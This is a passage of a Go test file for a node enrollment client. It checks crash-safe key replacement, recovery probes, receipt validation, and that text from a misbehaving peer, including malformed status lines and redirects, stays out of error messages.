	t.Helper()
	srv := httptest.NewServer(e.gw)
	url := srv.URL
	srv.Close()
	g, err := transport.ParseGateway(url, nil)
	if err != nil {
		t.Fatal(err)
	}
	return g
}

// rawGateway answers every request with the raw bytes resp (a peer that
// does not speak the protocol), returning a gateway that points at it.
func rawGateway(t *testing.T, resp string) *transport.Gateway {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				defer conn.Close()
				br := bufio.NewReader(conn)
				req, err := http.ReadRequest(br)
				if err != nil {
					return
				}
				io.Copy(io.Discard, req.Body)
				conn.Write([]byte(resp))
			}()
		}
	}()
	g, err := transport.ParseGateway("http://"+ln.Addr().String(), nil)
	if err != nil {
		t.Fatal(err)
	}
	return g
}

const transportSentinel = "SENTINEL-peer-text-7f3a"

var peerAnswers = map[string]string{
	"malformed status line": "HTTP/1.1 " + transportSentinel + " OK\r\nContent-Length: 0\r\n\r\n",
	"redirect location":     "HTTP/1.1 307 Temporary Redirect\r\nLocation: http://" + transportSentinel + ".invalid/x?" + transportSentinel + "\r\nContent-Length: 0\r\n\r\n",
	"garbage":               transportSentinel + "\r\n\r\n",
}

// What a peer puts in a broken exchange (a status line, a redirect's
// Location) never reaches the enrollment's error.
func TestEnrollTransportErrorsHidePeerText(t *testing.T) {
	for name, resp := range peerAnswers {
		t.Run(name, func(t *testing.T) {
			e := setup(t)
			c := e.cfg
			c.Gateway = rawGateway(t, resp)
			_, err := enroll.Enroll(context.Background(), c)
			if err == nil || strings.Contains(err.Error(), transportSentinel) {
				t.Fatalf("error %v", err)
			}
			if e.state.HasPrimary() {
				t.Fatal("pinned")
			}
		})
	}
}

// The same for the probe of a staged candidate.
func TestEnrollProbeTransportErrorsHidePeerText(t *testing.T) {
	for name, resp := range peerAnswers {
		t.Run(name, func(t *testing.T) {
			e, token, _ := enrolledEnv(t)
			e.gw.AddToken(token, "n252")
			e.gw.OnEnroll = lostAnswer
			c := e.cfg
			c.Replace = true
			if _, err := enroll.Enroll(context.Background(), c); err == nil {
				t.Fatal("a lost answer enrolled")
			}
			key := stagedKey(t, e)
			c.Gateway = rawGateway(t, resp)
			_, err := enroll.Enroll(context.Background(), c)
			if err == nil || strings.Contains(err.Error(), transportSentinel) || !strings.Contains(err.Error(), "earlier attempt") {
				t.Fatalf("probe error %v", err)
			}
			if !bytes.Equal(stagedKey(t, e), key) {
				t.Fatal("the staged key changed")
			}
		})
	}
}

// An empty staging directory (a crash at the very end of a roll-forward)
// is no obstacle: it is cleaned up and the re-enrollment runs.
func TestEnrollReplaceOverEmptyStaging(t *testing.T) {
	e, token, first := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	if err := os.Mkdir(filepath.Join(e.state.Dir, identity.ReplaceDir), 0o700); err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace = true
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	if res.Recovered || res.NodeID == first.NodeID {
		t.Fatalf("result %+v", res)
	}
	if _, err := os.Stat(filepath.Join(e.state.Dir, identity.ReplaceDir)); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("staging left behind: %v", err)
	}
}

// A staged candidate whose boot has no sequence number left is not probed
// (the seq would leave the wire's range): refused, nothing changed.
func TestEnrollReplaceProbeSeqExhausted(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	_, priv, _ := ed25519.GenerateKey(nil)
	pin := e.cfg.Token.PinPrefix
	if err := e.state.StageReplacement(&identity.Replacement{Key: priv, Spec: e.cfg.Spec,
		BootID: identity.BootID(99, [8]byte{1}), NextSeq: proto.MaxWireSize, PinPrefix: hex.EncodeToString(pin[:])}); err != nil {
		t.Fatal(err)
	}
	rec, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.ReplaceRecordFile))
	seen := len(e.gw.Seen())
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); err == nil || !strings.Contains(err.Error(), "sequence number") {
		t.Fatalf("probe at the last seq: %v", err)
	}
	if len(e.gw.Seen()) != seen {
		t.Fatal("the gateway was contacted")
	}
	if b, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.ReplaceRecordFile)); !bytes.Equal(b, rec) {
		t.Fatal("replace.json changed")
	}
}

// A retry refused (signed 4xx) whose second probe fails (here an answer
// nobody signed) keeps the staged candidate, and says so:
// errors.Is(err, ErrReplacementPending), with both failures in the error.
func TestEnrollReplaceInconclusiveSecondProbeIsPending(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	var probes atomic.Int64
	e.gw.OnSpec = func(proto.Envelope, []byte) fakegw.Reply {
		if probes.Add(1) == 1 {
			return e.gw.Refusal(401, "unknown_node")
		}
		return fakegw.Reply{Status: 200, Body: []byte(`{"v":1,"server_time_ms":1}`), Unsigned: true}
	}
	e.gw.OnEnroll = lostAnswer
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); !errors.Is(err, enroll.ErrReplacementPending) {
		t.Fatalf("a lost answer: %v, want ErrReplacementPending (the candidate is kept)", err)
	}
	key := stagedKey(t, e)
	e.gw.OnEnroll = nil
	_, err := enroll.Enroll(context.Background(), c)
	if !errors.Is(err, enroll.ErrReplacementPending) {
		t.Fatalf("retry: %v, want ErrReplacementPending", err)
	}
	if re, ok := errors.AsType[*enroll.RefusedError](err); !ok || re.Status != 401 {
		t.Fatalf("retry: %v, want the signed 401 kept in the error", err)
	}
	if probes.Load() != 2 || !strings.Contains(err.Error(), "not signed") {
		t.Fatalf("probes %d, error %v: want the second probe's failure reported", probes.Load(), err)
	}
	if !bytes.Equal(stagedKey(t, e), key) {
		t.Fatal("the staged key changed")
	}
}

// A retry of a sent candidate with another spec is refused before
// anything is sent: the gateway may hold the earlier spec with that key.
// The staged spec stays as it was, and a retry with it recovers.
func TestEnrollReplaceRetryKeepsTheSentSpec(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	var committed atomic.Bool
	e.gw.OnSpec = func(proto.Envelope, []byte) fakegw.Reply {
		if !committed.Load() {
			return e.gw.Refusal(401, "unknown_node")
		}
		return e.gw.Ack(proto.Ack{})
	}
	specA, _ := enroll.DefaultSpec("n252", "c1")
	specB, _ := enroll.DefaultSpec("n252", "c2")
	e.gw.OnEnroll = lostAnswer
	c := e.cfg
	c.Replace, c.Spec = true, specA
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a lost answer enrolled")
	}
	e.gw.OnEnroll = nil
	key := stagedKey(t, e)
	stagedSpec := filepath.Join(e.state.Dir, identity.ReplaceDir, identity.SpecFile)
	if b, _ := os.ReadFile(stagedSpec); !bytes.Equal(b, specA) {
		t.Fatal("setup: spec A not staged")
	}
	committed.Store(true) // the first attempt has committed by now
	seen := len(e.gw.Seen())
	c.Spec = specB
	_, err := enroll.Enroll(context.Background(), c)
	if !errors.Is(err, enroll.ErrReplacementPending) || !strings.Contains(err.Error(), "different spec") {
		t.Fatalf("retry with spec B: %v", err)
	}
	if len(e.gw.Seen()) != seen {
		t.Fatal("the retry with another spec sent a request")
	}
	if b, _ := os.ReadFile(stagedSpec); !bytes.Equal(b, specA) || !bytes.Equal(stagedKey(t, e), key) {
		t.Fatal("the staged spec or key changed")
	}
	c.Spec = specA
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil || !res.Recovered {
		t.Fatalf("retry with spec A: %+v %v", res, err)
	}
	if b, _ := os.ReadFile(filepath.Join(e.state.Dir, enroll.SpecFile)); !bytes.Equal(b, specA) {
		t.Fatalf("spec.json %s, want spec A", b)
	}
}

// blockLiveSpec makes the live spec.json a non-empty directory, so the
// roll-forward's rename onto it fails after the commit marker (a crash or
// I/O error mid-commit); unblock restores a file there.
func blockLiveSpec(t *testing.T, e *env) (unblock func()) {
	t.Helper()
	live := filepath.Join(e.state.Dir, enroll.SpecFile)
	if err := os.Remove(live); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(live, "blocker"), 0o700); err != nil {
		t.Fatal(err)
	}
	return func() {
		if err := os.RemoveAll(live); err != nil {
			t.Fatal(err)
		}
	}
}

func assertCommitIncomplete(t *testing.T, err error) {
	t.Helper()
	if !errors.Is(err, enroll.ErrCommitIncomplete) || errors.Is(err, enroll.ErrReplacementPending) {
		t.Fatalf("error %v: want ErrCommitIncomplete and not ErrReplacementPending", err)
	}
	if !strings.Contains(err.Error(), "do NOT remove") || strings.Contains(err.Error(), "to abandon") {
		t.Fatalf("error %q: must warn against removing the staging, never advise it", err)
	}
}

// The primary accepted the candidate (a recovery probe answered 200) but
// the commit fails part way: the error warns not to remove the staging,
// which holds the only copy of the accepted key, and the next Open
// finishes the commit.
func TestEnrollReplaceCommitFailureAfterRecovery(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.OnEnroll = lostAnswer
	c := e.cfg
	c.Replace = true
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a lost answer enrolled")
	}
	seen := e.gw.Seen()
	accepted := seen[len(seen)-1].Env.NodeID
	unblock := blockLiveSpec(t, e)
	_, err := enroll.Enroll(context.Background(), c) // the probe finds it taken
	assertCommitIncomplete(t, err)
	unblock()
	finishByOpen(t, e, accepted)
}

// The same when the enrollment's own signed 200 is followed by a failed
// commit.
func TestEnrollReplaceCommitFailureAfterAccept(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	unblock := blockLiveSpec(t, e)
	c := e.cfg
	c.Replace = true
	_, err := enroll.Enroll(context.Background(), c)
	assertCommitIncomplete(t, err)
	seen := e.gw.Seen()
	accepted := seen[len(seen)-1].Env.NodeID
	unblock()
	finishByOpen(t, e, accepted)
}

// finishByOpen reopens the state directory: the committed replacement
// rolls forward, node.key becomes the accepted candidate (nodeID).
func finishByOpen(t *testing.T, e *env, nodeID string) {
	t.Helper()
	dir := e.state.Dir
	e.state.Close()
	st, err := identity.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	if k, err := st.LoadKey(); err != nil || identity.NodeID(k) != nodeID {
		t.Fatalf("node.key is not the accepted candidate %s after Open (%v)", nodeID, err)
	}
	if _, err := os.Stat(filepath.Join(dir, identity.ReplaceDir)); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("staging left after Open: %v", err)
	}
}

// assertUnconfirmed: refused (ErrReplacementPending) naming the candidate
// node_id, warning against removing the staging unconfirmed, never
// advising it.
func assertUnconfirmed(t *testing.T, err error, nodeID string) {
	t.Helper()
	if !errors.Is(err, enroll.ErrReplacementPending) {
		t.Fatalf("error %v: want ErrReplacementPending", err)
	}
	msg := err.Error()
	if !strings.Contains(msg, nodeID) || !strings.Contains(msg, "do NOT remove state/"+identity.ReplaceDir+
		" until you confirm on the target primary whether that candidate was already accepted") || strings.Contains(msg, "abandon") {
		t.Fatalf("error %q: want node_id %s and a warning against removing the staging unconfirmed", msg, nodeID)
	}
}

// lastNodeID is the node id of the last request the gateway accepted.
func lastNodeID(e *env) string {
	seen := e.gw.Seen()
	return seen[len(seen)-1].Env.NodeID
}

// Toward a new primary, the gateway accepts the candidate and the commit
// fails after writing primary.pub into the staging, before COMMITTED: the
// retry finishes the commit without a request, though the live identity
// pins another primary.
func TestEnrollReplaceCrossPrimaryRecoversFromStagedPrimary(t *testing.T) {
	e, _, _ := enrolledEnv(t)
	_, newPrimary, _ := ed25519.GenerateKey(nil)
	e.gw.Primary = newPrimary
	c := e.cfg
	c.Replace, c.Token = true, tokenFor(t, e.gw, newPrimary)
	e.gw.OnEnroll = lostAnswer
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a lost answer enrolled")
	}
	accepted, key := lastNodeID(e), stagedKey(t, e)
	pub := newPrimary.Public().(ed25519.PublicKey)
	if err := identity.WriteFileDurable(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.PrimaryPubFile),
		[]byte(proto.B64U(pub)+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	e.gw.OnEnroll = nil
	c.Gateway = closedGateway(t, e)
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatalf("retry: %v, want it recovered offline", err)
	}
	if !res.Recovered || res.NodeID != accepted || res.PrimaryKeyID != proto.KeyID(pub) {
		t.Fatalf("result %+v, want recovered %s", res, accepted)
	}
	if live, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.KeyFile)); !bytes.Equal(live, key) {
		t.Fatal("node.key is not the accepted candidate")
	}
	if p, err := e.state.PrimaryPub(); err != nil || !p.Equal(pub) {
		t.Fatalf("primary.pub is not the new primary (%v)", err)
	}
}

// stageAccepted leaves state/replace-pending as a commit that failed
// after writing primary.pub, before COMMITTED: the gateway accepted the
// candidate (its answer lost) and primary.pub proves it. It returns the
// accepted node id.
func stageAccepted(t *testing.T, e *env, c enroll.Config) string {
	t.Helper()
	e.gw.OnEnroll = lostAnswer
	if _, err := enroll.Enroll(context.Background(), c); err == nil {
		t.Fatal("a lost answer enrolled")
	}
	e.gw.OnEnroll = nil
	if err := identity.WriteFileDurable(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.PrimaryPubFile),
		[]byte(proto.B64U(e.gw.Primary.Public().(ed25519.PublicKey))+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	return lastNodeID(e)
}

// With the accepting primary staged, a retry with another spec or a token
// for another primary is ErrCommitIncomplete (never advice to remove the
// staging) and sends nothing; the matching retry commits without a
// request.
func TestEnrollReplaceStagedPrimaryFinishesOffline(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	c := e.cfg
	c.Replace = true
	accepted := stageAccepted(t, e, c)
	key := stagedKey(t, e)
	before := snapshotEnrolled(t, e.state.Dir)
	c.Gateway = closedGateway(t, e)
	seen := len(e.gw.Seen())

	otherSpec := c
	otherSpec.Spec = []byte(`{"v":1,"name":"other"}`)
	_, otherPrimary, _ := ed25519.GenerateKey(nil)
	otherToken := c
	otherToken.Token = tokenFor(t, e.gw, otherPrimary)
	for name, cc := range map[string]enroll.Config{"another spec": otherSpec, "another primary": otherToken} {
		_, err := enroll.Enroll(context.Background(), cc)
		assertCommitIncomplete(t, err)
		if !strings.Contains(err.Error(), accepted) {
			t.Fatalf("%s: %q does not name node_id %s", name, err, accepted)
		}
		if !bytes.Equal(stagedKey(t, e), key) {
			t.Fatalf("%s: the staged key changed", name)
		}
		assertEnrolledUntouched(t, e.state.Dir, before)
	}

	// The matching retry may carry another token B for the same primary:
	// the receipt still names the token the primary accepted (A).
	tokenA := c.Token
	tokenB := tokenFor(t, e.gw, e.gw.Primary)
	c.Token = tokenB
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatalf("matching retry: %v, want it committed offline", err)
	}
	if !res.Recovered || res.NodeID != accepted {
		t.Fatalf("result %+v, want recovered %s", res, accepted)
	}
	if live, _ := os.ReadFile(filepath.Join(e.state.Dir, identity.KeyFile)); !bytes.Equal(live, key) {
		t.Fatal("node.key is not the accepted candidate")
	}
	rc, err := e.state.LoadReceipt()
	if sum := sha256.Sum256([]byte(tokenA.Raw)); err != nil || rc == nil || rc.TokenHash != hex.EncodeToString(sum[:]) {
		t.Fatalf("receipt %+v (%v), want token A's hash", rc, err)
	}
	c.Token = tokenA
	if res, err := enroll.Enroll(context.Background(), c); err != nil || !res.Recovered || res.NodeID != accepted {
		t.Fatalf("rerun with A: %+v, %v; want recovered %s", res, err, accepted)
	}
	if len(e.gw.Seen()) != seen {
		t.Fatal("the gateway was contacted")
	}
	// B was never spent: rerunning it is a new re-enrollment, sent.
	c.Token, c.Gateway = tokenB, e.cfg.Gateway
	res, err = enroll.Enroll(context.Background(), c)
	if err != nil || res.Recovered || res.NodeID == accepted || len(e.gw.Seen()) == seen {
		t.Fatalf("rerun with B: %+v, %v; want a new enrollment sent", res, err)
	}
}

// A finished (its receipt installed); a later attempt B leaves a staged
// candidate whose outcome is unknown. Rerunning A reports A recovered
// from the receipt, without probing (or committing) B.
func TestEnrollReplaceReceiptBeforeProbingALaterCandidate(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	c := e.cfg
	c.Replace = true
	resA, err := enroll.Enroll(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	b := c
	b.Token = tokenFor(t, e.gw, e.gw.Primary)
	e.gw.OnEnroll = lostAnswer
	if _, err := enroll.Enroll(context.Background(), b); !errors.Is(err, enroll.ErrReplacementPending) {
		t.Fatalf("attempt B: %v, want its candidate kept", err)
	}
	e.gw.OnEnroll = nil
	keyB := stagedKey(t, e)
	before := snapshotEnrolled(t, e.state.Dir)
	seen := len(e.gw.Seen())
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil || !res.Recovered || res.NodeID != resA.NodeID || res.BootID != resA.BootID {
		t.Fatalf("rerun A: %+v, %v; want A (%s) recovered", res, err, resA.NodeID)
	}
	if len(e.gw.Seen()) != seen {
		t.Fatal("the gateway was contacted")
	}
	if !bytes.Equal(stagedKey(t, e), keyB) {
		t.Fatal("B's staged candidate changed")
	}
	assertEnrolledUntouched(t, e.state.Dir, before)
}

// A receipt that fails validation fails enroll --replace closed: nothing
// sent, nothing changed.
func TestEnrollReplaceRefusesInvalidReceipt(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	rp := filepath.Join(e.state.Dir, identity.ReceiptFile)
	for name, body := range map[string]string{
		"no token_hash":   `{"v":1,"node_id":"` + strings.Repeat("ab", 32) + `","boot_id":"","primary_key_id":"` + strings.Repeat("cd", 32) + `"}`,
		"null token_hash": `{"v":1,"token_hash":null,"node_id":"` + strings.Repeat("ab", 32) + `","boot_id":"","primary_key_id":"` + strings.Repeat("cd", 32) + `"}`,
		"invalid node_id": `{"v":1,"token_hash":"` + strings.Repeat("5a", 32) + `","node_id":"n","boot_id":"","primary_key_id":"` + strings.Repeat("cd", 32) + `"}`,
		"TOKEN_HASH key":  `{"v":1,"TOKEN_HASH":"` + strings.Repeat("5a", 32) + `","node_id":"` + strings.Repeat("ab", 32) + `","boot_id":"","primary_key_id":"` + strings.Repeat("cd", 32) + `"}`,
		"TOKEN_HASH too": `{"v":1,"token_hash":"` + strings.Repeat("5a", 32) + `","TOKEN_HASH":"` + strings.Repeat("6b", 32) +
			`","node_id":"` + strings.Repeat("ab", 32) + `","boot_id":"","primary_key_id":"` + strings.Repeat("cd", 32) + `"}`,
		"null boot_id":    `{"v":1,"token_hash":"` + strings.Repeat("5a", 32) + `","node_id":"` + strings.Repeat("ab", 32) + `","boot_id":null,"primary_key_id":"` + strings.Repeat("cd", 32) + `"}`,
		"omitted boot_id": `{"v":1,"token_hash":"` + strings.Repeat("5a", 32) + `","node_id":"` + strings.Repeat("ab", 32) + `","primary_key_id":"` + strings.Repeat("cd", 32) + `"}`,
		"string v":        `{"v":"1","token_hash":"` + strings.Repeat("5a", 32) + `","node_id":"` + strings.Repeat("ab", 32) + `","boot_id":"","primary_key_id":"` + strings.Repeat("cd", 32) + `"}`,
	} {
		if err := os.WriteFile(rp, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		before := snapshotEnrolled(t, e.state.Dir)
		seen := len(e.gw.Seen())
		c := e.cfg
		c.Replace = true
		_, err := enroll.Enroll(context.Background(), c)
		if err == nil || !strings.Contains(err.Error(), identity.ReceiptFile) || !strings.Contains(err.Error(), "nothing sent") {
			t.Fatalf("%s: %v, want a refusal naming the receipt", name, err)
		}
		if len(e.gw.Seen()) != seen {
			t.Fatalf("%s: the gateway was contacted", name)
		}
		assertEnrolledUntouched(t, e.state.Dir, before)
	}
}

// commitCrashed enrolls a replacement whose commit stops after COMMITTED
// (the live spec.json cannot be replaced), then reopens the state, which
// rolls it forward. It returns the accepted node id and its boot.
func commitCrashed(t *testing.T, e *env, c enroll.Config) (nodeID, bootID string) {
	t.Helper()
	unblock := blockLiveSpec(t, e)
	_, err := enroll.Enroll(context.Background(), c)
	assertCommitIncomplete(t, err)
	if _, serr := os.Lstat(filepath.Join(e.state.Dir, identity.ReplaceDir, identity.CommittedFile)); serr != nil {
		t.Fatalf("setup: no commit marker: %v", serr)
	}
	unblock()
	seen := e.gw.Seen()
	nodeID, bootID = seen[len(seen)-1].Env.NodeID, seen[len(seen)-1].Env.BootID
	finishByOpen(t, e, nodeID)
	return nodeID, bootID
}

// After a commit crashed past its marker (rolled forward by the next
// Open, COMMITTED gone), the same, spent token reports the re-enrollment
// recovered, every time, without a request; a fresh token for the same
// primary and spec is a new re-enrollment, sent to the gateway.
func TestEnrollReplaceAfterRolledForwardCommit(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	c := e.cfg
	c.Replace = true
	accepted, bootID := commitCrashed(t, e, c)
	st, err := identity.Open(e.state.Dir)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() })
	c.State = st
	offline := c
	offline.Gateway = closedGateway(t, e)
	seen := len(e.gw.Seen())
	for range 2 {
		res, err := enroll.Enroll(context.Background(), offline)
		if err != nil {
			t.Fatalf("same token after the roll-forward: %v", err)
		}
		if !res.Recovered || res.NodeID != accepted || res.BootID != bootID ||
			res.PrimaryKeyID != proto.KeyID(e.gw.Primary.Public().(ed25519.PublicKey)) {
			t.Fatalf("result %+v, want recovered %s boot %s", res, accepted, bootID)
		}
	}
	if len(e.gw.Seen()) != seen {
		t.Fatal("the gateway was contacted")
	}
	// A receipt naming another node than the live one: refused.
	rp := filepath.Join(st.Dir, identity.ReceiptFile)
	orig, _ := os.ReadFile(rp)
	if err := os.WriteFile(rp, bytes.Replace(orig, []byte(accepted), []byte(strings.Repeat("ab", 32)), 1), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := enroll.Enroll(context.Background(), offline); err == nil || !strings.Contains(err.Error(), "no longer that one") {
		t.Fatalf("receipt for another node: %v", err)
	}
	if err := os.WriteFile(rp, orig, 0o600); err != nil {
		t.Fatal(err)
	}
	// Another spec with the spent token: refused, nothing sent.
	otherSpec := offline
	otherSpec.Spec = []byte(`{"v":1,"name":"other"}`)
	if _, err := enroll.Enroll(context.Background(), otherSpec); err == nil || !strings.Contains(err.Error(), "nothing sent") {
		t.Fatalf("spent token, another spec: %v", err)
	}

	fresh := c
	fresh.Token = tokenFor(t, e.gw, e.gw.Primary)
	res, err := enroll.Enroll(context.Background(), fresh)
	if err != nil {
		t.Fatalf("fresh token: %v", err)
	}
	if res.Recovered || res.NodeID == accepted || lastNodeID(e) != res.NodeID || len(e.gw.Seen()) == seen {
		t.Fatalf("fresh token: %+v, want a new enrollment sent to the gateway", res)
	}
}

// A sent staging from before token_hash: if the gateway took its
// candidate, the probe recovers it and the receipt names this run's
// token; if not, it is not sent again (its token is unknown): refused,
// ErrReplacementPending, the staging kept.
func TestEnrollReplaceLegacyStagingWithoutTokenHash(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.RefuseUnknownNodes = true
	pub, priv, _ := ed25519.GenerateKey(nil)
	if err := e.state.StageReplacement(&identity.Replacement{Key: priv, Spec: e.cfg.Spec, BootID: identity.BootID(99, [8]byte{1}),
		NextSeq: 1, PinPrefix: hex.EncodeToString(e.cfg.Token.PinPrefix[:])}); err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace = true
	before := snapshotEnrolled(t, e.state.Dir)
	seen := len(e.gw.Seen())
	_, err := enroll.Enroll(context.Background(), c)
	if !errors.Is(err, enroll.ErrReplacementPending) || !strings.Contains(err.Error(), "did not record which token") {
		t.Fatalf("legacy staging, unknown: %v, want ErrReplacementPending", err)
	}
	if got := requestPaths(e, seen); got != "/node/v1/spec" {
		t.Fatalf("requests %q, want the probe only", got)
	}
	if r, err := e.state.LoadReplacement(); err != nil || r == nil || !r.Key.Equal(priv) || r.TokenHash != "" {
		t.Fatalf("legacy staging changed: %+v, %v", r, err)
	}
	assertEnrolledUntouched(t, e.state.Dir, before)

	e.gw.AddNode(pub)
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil || !res.Recovered || res.NodeID != identity.NodeID(priv) {
		t.Fatalf("legacy staging: %+v, %v; want it recovered", res, err)
	}
	rc, err := e.state.LoadReceipt()
	if sum := sha256.Sum256([]byte(c.Token.Raw)); err != nil || rc == nil || rc.TokenHash != hex.EncodeToString(sum[:]) {
		t.Fatalf("receipt %+v (%v), want this token's hash", rc, err)
	}
}

// A legacy recovery interrupted after the acceptance was made durable
// (primary.pub staged, the receipt's token not yet): even if the gateway
// now says unknown_node (an older ledger restored), the retry, with any
// token for that primary, finishes the commit offline and never sends the
// enrollment again.
func TestEnrollReplaceInterruptedLegacyRecoveryFinishesOffline(t *testing.T) {
	e, token, _ := enrolledEnv(t)
	e.gw.AddToken(token, "n252")
	e.gw.RefuseUnknownNodes = true
	_, priv, _ := ed25519.GenerateKey(nil)
	if err := e.state.StageReplacement(&identity.Replacement{Key: priv, Spec: e.cfg.Spec, BootID: identity.BootID(99, [8]byte{1}),
		NextSeq: 1, PinPrefix: hex.EncodeToString(e.cfg.Token.PinPrefix[:])}); err != nil {
		t.Fatal(err)
	}
	// What recoverIfTaken leaves when stopped right after its first write.
	if err := e.state.StageAcceptedPrimary(e.gw.Primary.Public().(ed25519.PublicKey)); err != nil {
		t.Fatal(err)
	}
	c := e.cfg
	c.Replace, c.Token = true, tokenFor(t, e.gw, e.gw.Primary)
	seen := len(e.gw.Seen())
	res, err := enroll.Enroll(context.Background(), c)
	if err != nil || !res.Recovered || res.NodeID != identity.NodeID(priv) {
		t.Fatalf("retry: %+v, %v; want the accepted candidate finished", res, err)
	}
	if got := requestPaths(e, seen); got != "" {
		t.Fatalf("requests %q, want none", got)
	}
	if k, err := e.state.LoadKey(); err != nil || !k.Equal(priv) {
		t.Fatalf("node.key is not the accepted candidate (%v)", err)
	}
}
